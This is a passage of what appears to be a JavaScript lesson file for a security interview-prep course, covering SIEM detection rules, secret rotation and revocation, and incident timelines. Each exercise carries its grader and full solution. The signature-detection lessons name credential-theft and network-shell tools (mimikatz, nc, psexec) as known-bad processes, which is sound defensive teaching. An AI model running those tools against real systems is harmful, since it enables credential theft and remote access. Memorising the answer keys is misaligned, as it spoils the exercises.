            and sorted(_r.get("run_as_root", [])) == ["api-5d", "debug-shell"]
            and sorted(_r.get("latest_image", [])) == ["api-5d", "debug-shell"]
            and sorted(_r.get("secrets_in_env", [])) == ["api-5d"]):
        _passed = True; _feedback = "🏆 BOSS DEFEATED. You built a Kubernetes pod-security auditor — the core of an admission policy engine. You're interview-ready."
    else:
        _feedback = f"Report must have the four finding lists. Got {_r}."
`,
    hints: [
      "Grab pods = k8s.list_pods() once.",
      "Four comprehensions: privileged, runAsRoot, image endswith ':latest', envSecrets truthy.",
      "Return them in a dict with keys privileged / run_as_root / latest_image / secrets_in_env.",
    ],
    solution: `def audit_pods(k8s):\n    pods = k8s.list_pods()\n    return {\n        "privileged": sorted(p["name"] for p in pods if p["privileged"]),\n        "run_as_root": sorted(p["name"] for p in pods if p["runAsRoot"]),\n        "latest_image": sorted(p["name"] for p in pods if p["image"].endswith(":latest")),\n        "secrets_in_env": sorted(p["name"] for p in pods if p["envSecrets"]),\n    }\n\nreport = audit_pods(k8s)\nprint(report)`,
  },

  /* ================= WORLD 14: DETECTION ENGINEERING (SIEM) ================= */
  {
    id: "l67", world: "w14", title: "Filter the Stream", xp: 120,
    deepDive: `A SIEM ingests a firehose of events; detection starts by narrowing to the relevant subset. The <code>siem</code> client yields event dicts:
<pre>for e in siem.list_events():
    e["type"]    # "login" / "process" / ...
    e["user"], e["host"], e["result"], e["name"]
fails = [e for e in siem.list_events()
         if e["type"] == "login" and e["result"] == "fail"]</pre>
<p>Filtering by type + outcome is the first stage of every rule — reduce volume before you reason.</p>`,
    examples: [
      `<b>Failed logins:</b> filter type == login and result == fail, then count.`,
      `<b>Real world:</b> this is a SIEM query — Splunk <code>index=auth action=failure</code> or KQL <code>SigninLogs | where ResultType != 0</code>.`,
    ],
    pitfalls: [
      `Filtering too late (after expensive work) wastes compute — narrow early.`,
      `Field names/values vary by source — normalize events to a schema (ECS/OCSF) before cross-source rules.`,
      `Over-filtering can drop the context an analyst needs — keep enough fields to investigate.`,
    ],
    why: `Every detection begins with a filter. Framing it as "a SIEM query" (Splunk/KQL) connects the Python skill to the tools interviewers use.`,
    keyPoints: [
      "Stage 1 of detection = filter the stream to relevant events.",
      "Narrow early; normalize fields across sources (ECS/OCSF).",
      "Equivalent to a SIEM query (SPL/KQL).",
    ],
    references: [
      { title: "Elastic Common Schema (ECS)", url: "https://www.elastic.co/guide/en/ecs/current/index.html" },
      { title: "OCSF — Open Cybersecurity Schema Framework", url: "https://schema.ocsf.io/" },
      { title: "MITRE ATT&CK", url: "https://attack.mitre.org/" },
      { title: "Sigma — detection rules", url: "https://github.com/SigmaHQ/sigma" },
    ],
    story: `🚨 Raw events are available as <code>siem</code>. Detection starts with filtering the firehose down to what matters.`,
    concept: `Each event is a dict:
<pre>for e in siem.list_events():
    e["type"]    # "login" / "process"
    e["user"], e["host"], e["result"], e["name"]</pre>`,
    task: `Build <code>failed_logins</code> — the events where <code>type</code> is <code>"login"</code> and <code>result</code> is <code>"fail"</code>. Store the count in <code>fail_count</code> (expect 6).`,
    starter: `# collect failed login events, then count them\n`,
    check: `
if 'fail_count' not in globals():
    _feedback = "Create fail_count."
elif fail_count == 6 and isinstance(globals().get("failed_logins"), list):
    _passed = True; _feedback = "Filtered the stream — step one of every detection. 🚨"
else:
    _feedback = f"Expected 6 failed logins, got {globals().get('fail_count')}."
`,
    hints: ["Filter on e['type']=='login' and e['result']=='fail'.", "failed_logins = [e for e in siem.list_events() if e['type']=='login' and e['result']=='fail']", "Once you have the failed-login events, the count is just how many there are."],
    solution: `failed_logins = [e for e in siem.list_events() if e["type"] == "login" and e["result"] == "fail"]\nfail_count = len(failed_logins)\nprint(fail_count)`,
  },
  {
    id: "l68", world: "w14", title: "Threshold Alert", xp: 140,
    deepDive: `One failed login is noise; many from one source is an attack. A <b>threshold</b> rule tallies then flags over a limit:
<pre>from collections import Counter
fails = Counter(e["user"] for e in events
                if e["type"]=="login" and e["result"]=="fail")
brute = [u for u, n in fails.items() if n >= 5]</pre>
<p>Real rules add a <b>time window</b> ("5 fails in 60s") so slow, spread-out attempts are judged separately from bursts.</p>`,
    examples: [
      `<b>Brute force:</b> 5+ failed logins for one user → alert.`,
      `<b>Windowed:</b> "100 requests/min from one IP" (rate) rather than 100 ever.`,
    ],
    pitfalls: [
      `No time window → a low-and-slow attacker stays under a lifetime count; window your tallies.`,
      `A single static threshold fits poorly across users/hosts — baselining (UEBA) adapts per entity.`,
      `Too low floods analysts; too high misses attacks — tune against real traffic.`,
    ],
    why: `Threshold rules are the most common SIEM detection. Knowing they need time windows (and that UEBA/baselining improves on static thresholds) is the depth that lands.`,
    keyPoints: [
      "Tally then flag over a limit = threshold detection.",
      "Add time windows / rates, not lifetime counts.",
      "Tune thresholds; baselining beats one static value.",
    ],
    references: [
      { title: "Sigma — Detection rule format", url: "https://github.com/SigmaHQ/sigma" },
      { title: "MITRE ATT&CK — Brute Force (T1110)", url: "https://attack.mitre.org/techniques/T1110/" },
      { title: "MITRE ATT&CK", url: "https://attack.mitre.org/" },
    ],
    story: `A single failed login is noise. Many from one user is a brute-force attempt. Alert on the threshold.`,
    concept: `Tally per user, then keep those over the line:
<pre>from collections import Counter
fails = Counter(e["user"] for e in events
                if e["type"]=="login" and e["result"]=="fail")</pre>`,
    task: `Build <code>brute_force</code> — users with 5 or more failed logins (expect <code>['alice']</code>).`,
    starter: `from collections import Counter\n\n# users with >= 5 failed logins\n`,
    check: `
if 'brute_force' not in globals():
    _feedback = "Create brute_force."
elif sorted(brute_force) == ["alice"]:
    _passed = True; _feedback = "Threshold rule firing — the bread-and-butter SIEM detection. 📈"
else:
    _feedback = f"Expected ['alice'], got {brute_force}."
`,
    hints: ["Counter over failed-login users.", "Keep users with count >= 5.", "Tally failed logins per user with a Counter, then keep users at or above the threshold."],
    solution: `from collections import Counter\nfails = Counter(e["user"] for e in siem.list_events() if e["type"] == "login" and e["result"] == "fail")\nbrute_force = [u for u, n in fails.items() if n >= 5]\nprint(brute_force)`,
  },
  {
    id: "l69", world: "w14", title: "Correlate the Kill Chain", xp: 160,
    deepDive: `The strongest detections <b>correlate</b> multiple events, not single ones. "Many failures <i>then</i> a success" is a brute-force that worked — far higher-signal than fails or a success alone:
<pre>fails = Counter(e["user"] for e in events if login and result=="fail")
success = {e["user"] for e in events if login and result=="success"}
compromised = [u for u in success if fails[u] >= 5]</pre>
<p>Correlation across event types/time is what separates a SIEM from grep, and maps to MITRE ATT&CK chains (Credential Access → Initial Access).</p>`,
    examples: [
      `<b>Brute-force success:</b> user with 5+ fails AND a later success → likely compromised account.`,
      `<b>Other chains:</b> new-process (mimikatz) → lateral logon; impossible travel → sensitive data access.`,
    ],
    pitfalls: [
      `Order/time matter: a success <i>before</i> the fails isn't the same story — add time windows for real correlation.`,
      `Correlation across huge event sets is expensive — index/aggregate first (what SIEMs optimize).`,
      `More conditions = fewer false positives but more false negatives; tune deliberately.`,
    ],
    why: `"How is a SIEM better than grep?" → correlation. Demonstrating a multi-condition rule (fails + success) that maps to an ATT&CK chain is exactly the detection-engineering signal.`,
    keyPoints: [
      "Correlate multiple events/types for high-signal detections.",
      "Mind order and time windows, not just counts.",
      "Maps to MITRE ATT&CK technique chains.",
    ],
    references: [
      { title: "MITRE ATT&CK — Enterprise matrix", url: "https://attack.mitre.org/matrices/enterprise/" },
      { title: "MITRE ATT&CK — Brute Force (T1110)", url: "https://attack.mitre.org/techniques/T1110/" },
      { title: "MITRE ATT&CK", url: "https://attack.mitre.org/" },
      { title: "Sigma — detection rules", url: "https://github.com/SigmaHQ/sigma" },
    ],
    story: `The real signal isn't fails OR a success — it's many fails <b>followed by</b> a success (a brute-force that worked). Correlate the two.`,
    concept: `Combine a count rule with a set membership:
<pre>success_users = {e["user"] for e in events
                 if e["type"]=="login" and e["result"]=="success"}
compromised = [u for u in success_users if fails[u] >= 5]</pre>`,
    task: `Build <code>compromised</code> — users who both had 5+ failed logins AND a successful login (expect <code>['alice']</code>).`,
    starter: `from collections import Counter\n\n# users with >=5 fails AND a later success\n`,
    check: `
if 'compromised' not in globals():
    _feedback = "Create compromised."
elif sorted(compromised) == ["alice"]:
    _passed = True; _feedback = "Correlation across events — this is what separates SIEM from grep. 🔗"
else:
    _feedback = f"Expected ['alice'], got {compromised}. (carol logged in but had no fails.)"
`,
    hints: ["Count fails per user with Counter.", "Collect the set of users with a success.", "Among users who have a successful login, keep the ones whose failure count crosses the threshold."],
    solution: `from collections import Counter\nevents = siem.list_events()\nfails = Counter(e["user"] for e in events if e["type"] == "login" and e["result"] == "fail")\nsuccess_users = {e["user"] for e in events if e["type"] == "login" and e["result"] == "success"}\ncompromised = [u for u in success_users if fails[u] >= 5]\nprint(compromised)`,
  },
  {
    id: "l70", world: "w14", title: "Signature Detection", xp: 130,
    deepDive: `<b>Signature</b> detection matches known-bad indicators exactly — fast and precise for things that are always malicious:
<pre>bad = [e["host"] for e in events
       if e["type"]=="process" and e["name"] in KNOWN_BAD_PROCESSES]</pre>
<p>Signatures (hashes, tool names, YARA/Snort rules) catch <i>known</i> threats with low false positives, but miss <i>novel</i> ones — the complement to behavioral/anomaly detection.</p>`,
    examples: [
      `<b>Known-bad tool:</b> a process named <code>mimikatz.exe</code> → immediate high-severity hit.`,
      `<b>Signature families:</b> file-hash IOCs, YARA (file content), Snort/Suricata (network) all follow this model.`,
    ],
    pitfalls: [
      `Signatures miss zero-days and renamed/obfuscated tools — pair with behavioral detection.`,
      `Exact-match misses variants (<code>mimikatz64.exe</code>); consider patterns/hashes of behavior, not just names.`,
      `Stale signature lists rot — feed them from current threat intel.`,
    ],
    why: `Signature vs behavioral detection (and their trade-offs) is a classic detection-engineering discussion. Showing you'd combine both is the mature answer.`,
    keyPoints: [
      "Signatures match known-bad exactly: precise, low FP.",
      "They miss novel/obfuscated threats — combine with behavior.",
      "Feed signatures from fresh threat intel.",
    ],
    references: [
      { title: "YARA — Pattern matching for malware", url: "https://virustotal.github.io/yara/" },
      { title: "CrowdStrike — IOCs", url: "https://www.crowdstrike.com/en-us/cybersecurity-101/threat-intelligence/indicators-of-compromise-ioc/" },
      { title: "MITRE ATT&CK", url: "https://attack.mitre.org/" },
      { title: "Sigma — detection rules", url: "https://github.com/SigmaHQ/sigma" },
    ],
    story: `Some things are bad on sight. Match process events against a known-bad list.`,
    concept: `<code>KNOWN_BAD_PROCESSES</code> is provided by the environment (<code>mimikatz.exe</code>, <code>nc.exe</code>, <code>psexec.exe</code>).`,
    task: `Build <code>malware_hosts</code> — hosts running a process in <code>KNOWN_BAD_PROCESSES</code> (expect <code>['PC2']</code>).`,
    starter: `# find hosts running known-bad processes\n`,
    check: `
if 'malware_hosts' not in globals():
    _feedback = "Create malware_hosts."
elif sorted(malware_hosts) == ["PC2"]:
    _passed = True; _feedback = "Signature hit on mimikatz — classic credential-theft detection. 🎯"
else:
    _feedback = f"Expected ['PC2'], got {malware_hosts}."
`,
    hints: ["Filter process events whose name is in KNOWN_BAD_PROCESSES.", "Keep the host of every process event whose name is in the known-bad set."],
    solution: `malware_hosts = [e["host"] for e in siem.list_events() if e["type"] == "process" and e["name"] in KNOWN_BAD_PROCESSES]\nprint(malware_hosts)`,
  },
  {
    id: "l71", world: "w14", title: "Write a Detection Rule", xp: 140,
    deepDive: `Package detection logic as a reusable <b>rule</b> that emits structured <b>alerts</b> with a severity — so downstream systems can route/triage them:
<pre>def detect_malware(events):
    return [{"host": e["host"], "severity": "critical"}
            for e in events
            if e["type"]=="process" and e["name"] in KNOWN_BAD_PROCESSES]</pre>
<p>Structured alerts (dicts with rule, severity, subject, evidence) are what SOAR/ticketing consume. This mirrors how Sigma rules compile to per-SIEM queries.</p>`,
    examples: [
      `<b>Structured alert:</b> <code>{"rule": "...", "severity": "critical", "subject": host, "evidence": ...}</code>.`,
      `<b>Portable rules:</b> write once in Sigma, convert to Splunk/KQL/Elastic — the same idea as a reusable function.`,
    ],
    pitfalls: [
      `Free-text alerts can't be automated — emit structured fields (severity, entity, evidence).`,
      `Missing severity/entity means SOAR can't route or prioritize.`,
      `Rules without test cases silently break — unit-test detections like any code.`,
    ],
    why: `Detection-as-code (rules that output structured alerts, version-controlled and tested) is modern SOC practice. Building one shows you think in pipelines, not ad-hoc scripts.`,
    keyPoints: [
      "A rule = function emitting structured, severity-tagged alerts.",
      "Structured output enables SOAR routing/triage.",
      "Version-control and unit-test detections (detection-as-code).",
    ],
    references: [
      { title: "Sigma — Rule creation", url: "https://sigmahq.io/docs/basics/rules.html" },
      { title: "Detection Engineering (Elastic overview)", url: "https://www.elastic.co/security/detection-engineering" },
      { title: "MITRE ATT&CK", url: "https://attack.mitre.org/" },
      { title: "Sigma — detection rules", url: "https://github.com/SigmaHQ/sigma" },
    ],
    story: `Package detection logic as a reusable rule that emits structured alerts with a severity.`,
    concept: `A rule is a function returning alert dicts:
<pre>def detect_malware(events):
    return [{"host": e["host"], "severity": "critical"}
            for e in events
            if e["type"]=="process" and e["name"] in KNOWN_BAD_PROCESSES]</pre>`,
    task: `Write <code>detect_malware(events)</code> returning a list of <code>{"host", "severity": "critical"}</code> alerts for known-bad processes. Call it into <code>alerts</code>.`,
    starter: `# define detect_malware(events); then alerts = detect_malware(siem.list_events())\n`,
    check: `
if 'detect_malware' not in globals() or not callable(detect_malware):
    _feedback = "Define detect_malware(events)."
else:
    _a = globals().get("alerts")
    if _a == [{"host": "PC2", "severity": "critical"}]:
        _passed = True; _feedback = "A reusable detection rule emitting structured alerts. 🧩"
    else:
        _feedback = f"Expected [{{'host':'PC2','severity':'critical'}}], got {_a}."
`,
    hints: ["Return a list of dicts with host + severity.", 'severity is "critical"', 'Feed the event stream into your detector and keep the alerts it returns.'],
    solution: `def detect_malware(events):\n    return [{"host": e["host"], "severity": "critical"} for e in events if e["type"] == "process" and e["name"] in KNOWN_BAD_PROCESSES]\n\nalerts = detect_malware(siem.list_events())\nprint(alerts)`,
  },
  {
    id: "l72", world: "w14", title: "BOSS: Detection Pipeline", xp: 300,
    deepDive: `The capstone runs <b>multiple rules</b> over the stream and emits one <b>prioritized</b> alert feed — a SIEM correlation engine in miniature:
<pre>def run_detections(events):
    alerts = []
    # rule 1: malware (critical)   ... append structured alerts
    # rule 2: brute-force success (high)
    rank = {"critical":0,"high":1,"medium":2,"low":3}
    return sorted(alerts, key=lambda a: rank[a["severity"]])</pre>
<p>Rules are independent and composable; results are merged and sorted so the SOC sees criticals first.</p>`,
    examples: [
      `<b>Prioritized feed:</b> a critical malware alert sorts above a high brute-force alert.`,
      `<b>Extend:</b> add rules (impossible travel, data exfil) without touching existing ones — just append.`,
    ],
    pitfalls: [
      `Unprioritized alerts = alert fatigue; always sort/route by severity (and asset value).`,
      `Rules sharing mutable state cause flaky results — keep each pure over the event set.`,
      `No dedup/suppression floods on repeated events — add suppression windows in production.`,
    ],
    why: `"Design a detection pipeline" is a senior SOC/detection-engineering prompt. Independent composable rules → merged, prioritized, deduped alert feed is exactly the architecture they're after.`,
    keyPoints: [
      "Run many independent rules; merge + prioritize the alerts.",
      "Sort/route by severity and asset value to fight fatigue.",
      "Add dedup/suppression for production.",
    ],
    references: [
      { title: "Elastic — Detection engineering", url: "https://www.elastic.co/security/detection-engineering" },
      { title: "CrowdStrike — Next-Gen SIEM", url: "https://www.crowdstrike.com/en-us/platform/next-gen-siem/" },
      { title: "MITRE ATT&CK", url: "https://attack.mitre.org/" },
      { title: "Sigma — detection rules", url: "https://github.com/SigmaHQ/sigma" },
    ],
    story: `🏆 Final boss. Run multiple detection rules over the event stream and emit a single <b>prioritized</b> alert list — exactly what a SIEM correlation engine does.`,
    concept: `Combine two rules and sort critical-first:
<pre>def run_detections(events):
    alerts = []
    # malware (critical)
    for e in events:
        if e["type"]=="process" and e["name"] in KNOWN_BAD_PROCESSES:
            alerts.append({"rule":"malware","severity":"critical","subject":e["host"]})
    # brute-force success (high)
    fails = Counter(...); success = {...}
    for u in sorted(success):
        if fails[u] >= 5:
            alerts.append({"rule":"brute_force_success","severity":"high","subject":u})
    rank = {"critical":0,"high":1,"medium":2,"low":3}
    return sorted(alerts, key=lambda a: rank[a["severity"]])</pre>`,
    task: `Write <code>run_detections(events)</code> emitting malware (critical) + brute-force-success (high) alerts, sorted critical-first. Call it into <code>alerts</code>.`,
    starter: `from collections import Counter\n\n# define run_detections(events); then alerts = run_detections(siem.list_events())\n`,
    check: `
if 'run_detections' not in globals() or not callable(run_detections):
    _feedback = "Define run_detections(events)."
else:
    _a = globals().get("alerts")
    _ok = (isinstance(_a, list) and len(_a) == 2
           and _a[0].get("severity") == "critical" and _a[0].get("rule") == "malware" and _a[0].get("subject") == "PC2"
           and _a[1].get("severity") == "high" and _a[1].get("rule") == "brute_force_success" and _a[1].get("subject") == "alice")
    if _ok:
        _passed = True; _feedback = "🏆 BOSS DEFEATED. You built a multi-rule detection pipeline with prioritized alerts — real detection engineering. You're interview-ready."
    else:
        _feedback = f"Expected a critical malware (PC2) alert first, then a high brute_force_success (alice). Got {_a}."
`,
    hints: [
      "Rule 1: malware -> {'rule':'malware','severity':'critical','subject':host}.",
      "Rule 2: users with >=5 fails AND a success -> {'rule':'brute_force_success','severity':'high','subject':user}.",
      "Sort with a severity rank dict so critical comes before high.",
    ],
    solution: `from collections import Counter\n\ndef run_detections(events):\n    alerts = []\n    for e in events:\n        if e["type"] == "process" and e["name"] in KNOWN_BAD_PROCESSES:\n            alerts.append({"rule": "malware", "severity": "critical", "subject": e["host"]})\n    fails = Counter(e["user"] for e in events if e["type"] == "login" and e["result"] == "fail")\n    success = {e["user"] for e in events if e["type"] == "login" and e["result"] == "success"}\n    for u in sorted(success):\n        if fails[u] >= 5:\n            alerts.append({"rule": "brute_force_success", "severity": "high", "subject": u})\n    rank = {"critical": 0, "high": 1, "medium": 2, "low": 3}\n    return sorted(alerts, key=lambda a: rank[a["severity"]])\n\nalerts = run_detections(siem.list_events())\nprint(alerts)`,
  },

  /* ================= WORLD 15: SECRETS MANAGEMENT ================= */
  {
    id: "l73", world: "w15", title: "Find Stale Secrets", xp: 120,
    deepDive: `A credential that never rotates is a growing liability — the longer it lives, the more places it's been copied and the bigger the window if it leaks. Audit a vault for age:
<pre>stale = [s["name"] for s in vault.list_secrets() if s["age_days"] > 90]</pre>
<p>Real vaults (HashiCorp Vault, AWS Secrets Manager, Azure Key Vault) track creation/rotation timestamps and can report or auto-rotate on a schedule.</p>`,
    examples: [
      `<b>90-day policy:</b> flag any secret older than the rotation window.`,
      `<b>Dynamic secrets:</b> the ideal is secrets that auto-expire in minutes so "stale" can't happen.`,
    ],
    pitfalls: [
      `Age alone isn't risk — a widely-shared 60-day secret may beat a locked-down 200-day one; weight by exposure.`,
      `Rotating without updating every consumer breaks things — inventory who uses each secret first.`,
      `Some "secrets" (root keys) are high-blast-radius; rotate those most carefully, with a rollback plan.`,
    ],
    why: `Rotation policy is a baseline control (PCI/SOC 2 ask about it). "How do you manage secret lifecycle?" → inventory, age, rotate, and ideally dynamic/short-lived secrets.`,
    keyPoints: [
      "Older secrets = larger leak window; audit by age.",
      "Weight risk by exposure, not just age.",
      "Dynamic/short-lived secrets remove the staleness problem.",
    ],
    references: [
      { title: "HashiCorp Vault — Secrets & rotation", url: "https://developer.hashicorp.com/vault/docs/secrets" },
      { title: "AWS — Rotate Secrets Manager secrets", url: "https://docs.aws.amazon.com/secretsmanager/latest/userguide/rotating-secrets.html" },
      { title: "OWASP — Secrets Management Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" },
    ],
    story: `🔑 A secrets vault is available as <code>vault</code>. Credentials that haven't rotated in ages are a standing risk — find them.`,
    concept: `<pre>for s in vault.list_secrets():
    s["name"], s["age_days"], s["rotated"], s["revoked"]</pre>
Also: <code>vault.rotate(name)</code> (resets age to 0) and <code>vault.revoke(name)</code>.`,
    task: `Build <code>stale</code> — names of secrets older than 90 days (expect <code>['db-password', 'legacy-token']</code>).`,
    starter: `# find secrets older than 90 days\n`,
    check: `
if 'stale' not in globals():
    _feedback = "Create stale."
elif sorted(stale) == ["db-password", "legacy-token"]:
    _passed = True; _feedback = "Stale credentials surfaced — rotation candidates found. 🔑"
else:
    _feedback = f"Expected ['db-password','legacy-token'], got {stale}."
`,
    hints: ["Filter s['age_days'] > 90.", "Collect the names of secrets older than the 90-day threshold."],
    solution: `stale = [s["name"] for s in vault.list_secrets() if s["age_days"] > 90]\nprint(stale)`,
  },
  {
    id: "l74", world: "w15", title: "Rotate Everything Old", xp: 130,
    deepDive: `Rotation replaces a secret's value and resets its clock, shrinking the useful life of any leaked copy:
<pre>for s in vault.list_secrets():
    if s["age_days"] > 90:
        vault.rotate(s["name"])   # new value, age reset</pre>
<p>Automated, scheduled rotation (ideally zero-downtime with overlapping validity) is the goal — manual rotation gets skipped under pressure.</p>`,
    examples: [
      `<b>Bulk rotate:</b> rotate every secret past the policy age in one pass.`,
      `<b>Zero-downtime:</b> issue the new credential, deploy it, <i>then</i> revoke the old — so nothing breaks mid-rotation.`,
    ],
    pitfalls: [
      `Rotating a secret still referenced by running apps causes outages — coordinate (dual-valid window).`,
      `"Rotated" but consumers still cache the old value — ensure propagation.`,
      `Manual rotation doesn't scale or stay consistent — automate it.`,
    ],
    why: `Automated rotation is a hallmark of mature secret management and a frequent design question. The zero-downtime (overlap-then-revoke) detail signals real operational experience.`,
    keyPoints: [
      "Rotation caps a leaked secret's useful life.",
      "Automate on a schedule; prefer zero-downtime overlap.",
      "Coordinate with consumers to avoid outages.",
    ],
    references: [
      { title: "AWS — How rotation works", url: "https://docs.aws.amazon.com/secretsmanager/latest/userguide/rotate-secrets_how.html" },
      { title: "HashiCorp Vault — Dynamic secrets", url: "https://developer.hashicorp.com/vault/docs/secrets/databases" },
      { title: "OWASP — Secrets Management Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" },
    ],
    story: `Don't just report — rotate. Automated rotation shrinks the window a leaked key is useful.`,
    concept: `<pre>for s in vault.list_secrets():
    if s["age_days"] > 90:
        vault.rotate(s["name"])</pre>`,
    task: `Rotate every secret older than 90 days. Afterwards none should be older than 90 days.`,
    starter: `# rotate all stale secrets\n`,
    check: `
_still = [s["name"] for s in vault.list_secrets() if s["age_days"] > 90]
if not _still:
    _passed = True; _feedback = "All aged secrets rotated — blast radius minimized. 🔄"
else:
    _feedback = f"Still stale: {_still}. Loop and call vault.rotate(name) where age_days > 90."
`,
    hints: ["Loop the secrets.", "Inside the loop, rotate any secret whose age passes the threshold."],
    solution: `for s in vault.list_secrets():\n    if s["age_days"] > 90:\n        vault.rotate(s["name"])\nprint("rotated")`,
  },
  {
    id: "l75", world: "w15", title: "Leak Response", xp: 130,
    deepDive: `When a secret leaks (public repo, log, screenshot), <b>rotation isn't enough</b> — the old value is already in attacker hands. You must <b>revoke</b> it so the old value stops working:
<pre>vault.revoke("legacy-token")   # the old value is now dead</pre>
<p>Correct order: <b>revoke/disable → rotate/replace → investigate usage</b> (check logs for whether it was already abused). Treat any exposed secret as compromised.</p>`,
    examples: [
      `<b>Revoke first:</b> disabling the leaked key immediately cuts off the attacker, even before the new one is wired up.`,
      `<b>Then hunt:</b> search access logs for use of that credential from unexpected IPs/times.`,
    ],
    pitfalls: [
      `Deleting the commit/log but not revoking — the secret was scraped the instant it was public.`,
      `Rotating without revoking leaves the old value valid in parallel.`,
      `Skipping the log review misses that the leak may have already been used.`,
    ],
    why: `"A key just leaked — what do you do?" is a very common incident question. "Revoke, then rotate, then investigate — assume compromise" is the answer that shows real IR instinct.`,
    keyPoints: [
      "Exposed = compromised: revoke the old value immediately.",
      "Order: revoke → rotate → investigate usage.",
      "Deleting the commit/log is not remediation.",
    ],
    references: [
      { title: "GitHub — Remediating a leaked secret", url: "https://docs.github.com/en/code-security/secret-scanning/working-with-secret-scanning-and-push-protection/remediating-a-leaked-secret" },
      { title: "NIST SP 800-61 — Incident handling", url: "https://csrc.nist.gov/pubs/sp/800/61/r2/final" },
      { title: "OWASP — Secrets Management Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" },
    ],
    story: `A secret just leaked in a public repo. Rotation isn't enough — you must <b>revoke</b> it immediately so the old value is dead.`,
    concept: `<pre>vault.revoke("legacy-token")   # old value no longer valid</pre>
Assume any exposed credential is compromised: revoke, then rotate, then audit usage.`,
    task: `The secret <code>"legacy-token"</code> leaked. Revoke it (so its <code>revoked</code> flag becomes True).`,
    starter: `# revoke the leaked secret\n`,
    check: `
_s = vault._find("legacy-token") if hasattr(vault, "_find") else None
if _s is None:
    for _x in vault.list_secrets():
        if _x["name"] == "legacy-token":
            _s = _x
if _s and _s.get("revoked") is True:
    _passed = True; _feedback = "Leaked credential revoked — correct first move in leak response. 🚫"
else:
    _feedback = "legacy-token should be revoked. Use vault.revoke('legacy-token')."
`,
    hints: ["Use vault.revoke with the secret name.", "Revoke the leaked secret by name."],
    solution: `vault.revoke("legacy-token")\nprint(vault.list_secrets())`,
  },
  {
    id: "l76", world: "w15", title: "BOSS: Secrets Hygiene", xp: 260,
    deepDive: `Combine the lifecycle into one automated job: rotate everything stale, revoke anything known-leaked, and report what you did.
<pre>def secrets_hygiene(vault, leaked):
    stale = sorted(s["name"] for s in vault.list_secrets() if s["age_days"] > 90)
    for name in stale:
        vault.rotate(name)
    vault.revoke(leaked)
    return {"rotated": stale, "revoked": leaked}</pre>
<p>This is "secrets management as code" — scheduled, auditable, and repeatable, instead of manual one-offs.</p>`,
    examples: [
      `<b>Scheduled job:</b> run nightly to keep all secrets within policy age automatically.`,
      `<b>Event-driven revoke:</b> wire the <code>revoke</code> path to a secret-scanner alert for instant leak response.`,
    ],
    pitfalls: [
      `Mass rotation without consumer coordination = outages; stage with overlap windows.`,
      `A report that isn't persisted/audited can't prove compliance — log every action.`,
      `Revoking the wrong secret (typo in id) breaks prod — validate the target.`,
    ],
    why: `"Automate our secret lifecycle" is a real platform-security deliverable. Rotate + revoke + report, scheduled and audited, is exactly the mature design.`,
    keyPoints: [
      "Automate the full lifecycle: rotate stale, revoke leaked, report.",
      "Schedule it and persist an audit log.",
      "Coordinate rotation to avoid outages.",
    ],
    references: [
      { title: "HashiCorp Vault docs", url: "https://developer.hashicorp.com/vault/docs" },
      { title: "AWS Secrets Manager — Best practices", url: "https://docs.aws.amazon.com/secretsmanager/latest/userguide/best-practices.html" },
      { title: "OWASP — Secrets Management Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" },
    ],
    story: `🏆 Write the secrets-hygiene job: find stale secrets, rotate them all, and revoke a known-leaked one — then report what you did.`,
    concept: `<pre>def secrets_hygiene(vault, leaked):
    stale = sorted(s["name"] for s in vault.list_secrets() if s["age_days"] > 90)
    for name in stale:
        vault.rotate(name)
    vault.revoke(leaked)
    return {"rotated": stale, "revoked": leaked}</pre>`,
    task: `Write <code>secrets_hygiene(vault, leaked)</code> that rotates all 90+ day secrets and revokes <code>leaked</code>, returning <code>{"rotated": [sorted names], "revoked": leaked}</code>. Call it with <code>leaked="legacy-token"</code> into <code>report</code>.`,
    starter: `# define secrets_hygiene(vault, leaked); then report = secrets_hygiene(vault, "legacy-token")\n`,
    check: `
if 'secrets_hygiene' not in globals() or not callable(secrets_hygiene):
    _feedback = "Define secrets_hygiene(vault, leaked)."
else:
    _r = globals().get("report")
    _leaked = None
    for _x in vault.list_secrets():
        if _x["name"] == "legacy-token":
            _leaked = _x
    _no_stale = not [s for s in vault.list_secrets() if s["age_days"] > 90]
    if (isinstance(_r, dict)
            and sorted(_r.get("rotated", [])) == ["db-password", "legacy-token"]
            and _r.get("revoked") == "legacy-token"
            and _no_stale and _leaked and _leaked["revoked"] is True):
        _passed = True; _feedback = "🏆 BOSS DEFEATED. Automated secrets hygiene — rotate, revoke, report. You're interview-ready."
    else:
        _feedback = f"Rotate all 90+ day secrets, revoke the leaked one, and report both. Got {_r}."
`,
    hints: [
      "Collect stale names FIRST (age_days > 90), sorted.",
      "Rotate each, then vault.revoke(leaked).",
      'Return a dict reporting which secrets you rotated and which you revoked.',
    ],
    solution: `def secrets_hygiene(vault, leaked):\n    stale = sorted(s["name"] for s in vault.list_secrets() if s["age_days"] > 90)\n    for name in stale:\n        vault.rotate(name)\n    vault.revoke(leaked)\n    return {"rotated": stale, "revoked": leaked}\n\nreport = secrets_hygiene(vault, "legacy-token")\nprint(report)`,
  },

  /* ================= WORLD 16: INCIDENT RESPONSE & FORENSICS ================= */
  {
    id: "l77", world: "w16", title: "Build the Timeline", xp: 120,
    deepDive: `The first analytical step in any investigation is ordering events into a <b>timeline</b> — it turns scattered logs into a story of what happened when:
<pre>ordered = sorted(events, key=lambda e: e["ts"])
timeline = [e["id"] for e in ordered]</pre>
<p><code>sorted(..., key=...)</code> sorts by any field without mutating the source. In real IR you normalize timestamps to <b>UTC</b> first so logs from different systems line up.</p>`,
    examples: [
      `<b>Order by time:</b> sort events by <code>ts</code> to reconstruct the sequence.`,
      `<b>Super timeline:</b> tools like Plaso/log2timeline merge disk, log, and memory artifacts into one ordered view.`,
    ],
    pitfalls: [
      `Mixed time zones / clock skew scramble the order — normalize to UTC and account for drift.`,
      `Second-granularity timestamps hide ordering within the same second — use sub-second where available.`,
      `Sorting in place with <code>.sort()</code> mutates the original; <code>sorted()</code> returns a new list.`,
    ],
    why: `"Walk me through investigating an incident" always starts with building a timeline. Mentioning UTC normalization and clock skew shows real forensic practice.`,
    keyPoints: [
      "Order events by timestamp to reconstruct the story.",
      "Normalize to UTC; beware clock skew and sub-second order.",
      "sorted(key=...) returns a new, unmutated list.",
    ],
    references: [
